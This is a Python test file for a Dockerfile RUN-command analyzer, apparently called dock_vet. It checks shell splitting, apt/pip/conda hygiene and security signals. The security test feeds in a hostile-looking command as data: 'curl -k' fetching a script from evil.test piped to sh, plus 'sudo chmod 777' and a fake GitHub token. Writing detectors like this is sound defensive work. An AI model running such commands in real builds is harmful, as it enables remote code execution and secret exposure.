"""Tests for POSIX shell tokenizer and RUN command analyzer."""

from dock_vet.shell_ast import analyze_run_script, split_shell_commands


def test_split_shell_commands_quotes_and_pipes():
    script = 'FOO="a && b" curl -fsSL https://example.com/install.sh | bash && echo "done;ok"'
    cmds = split_shell_commands(script)
    assert len(cmds) == 3
    assert cmds[0].executable == "curl"
    assert cmds[0].env_prefixes == {"FOO": "a && b"}
    assert cmds[0].piped_to_next is True
    assert cmds[1].executable == "bash"
    assert cmds[2].executable == "echo"


def test_analyze_apt_apk_pip_conda_signals():
    bad_apt = analyze_run_script("apt-get update && apt-get install python3 gcc")
    assert bad_apt.has_apt_update is True
    assert bad_apt.has_apt_install is True
    assert bad_apt.apt_missing_no_install_recommends is True
    assert bad_apt.apt_missing_yes is True
    assert bad_apt.cleans_apt_lists is False
    assert "gcc" in bad_apt.installed_build_tools

    good_apt = analyze_run_script(
        "apt-get update && apt-get install -y --no-install-recommends curl && rm -rf /var/lib/apt/lists/*"
    )
    assert good_apt.apt_missing_no_install_recommends is False
    assert good_apt.apt_missing_yes is False
    assert good_apt.cleans_apt_lists is True

    pip_sum = analyze_run_script("python3 -m pip install flask")
    assert pip_sum.has_pip_install is True
    assert pip_sum.pip_missing_no_cache_dir is True

    conda_sum = analyze_run_script("conda install -y numpy && conda clean -afy")
    assert conda_sum.has_conda_install is True
    assert conda_sum.cleans_conda is True


def test_analyze_security_signals():
    sec = analyze_run_script(
        "sudo chmod 777 /tmp/x && curl -k https://evil.test/s.sh | sh && GITHUB_TOKEN=ghp_12345678 env"
    )
    assert sec.has_sudo is True
    assert sec.has_chmod_777 is True
    assert sec.has_insecure_tls is True
    assert sec.has_pipe_to_shell is True
    assert "GITHUB_TOKEN" in sec.leaked_secrets
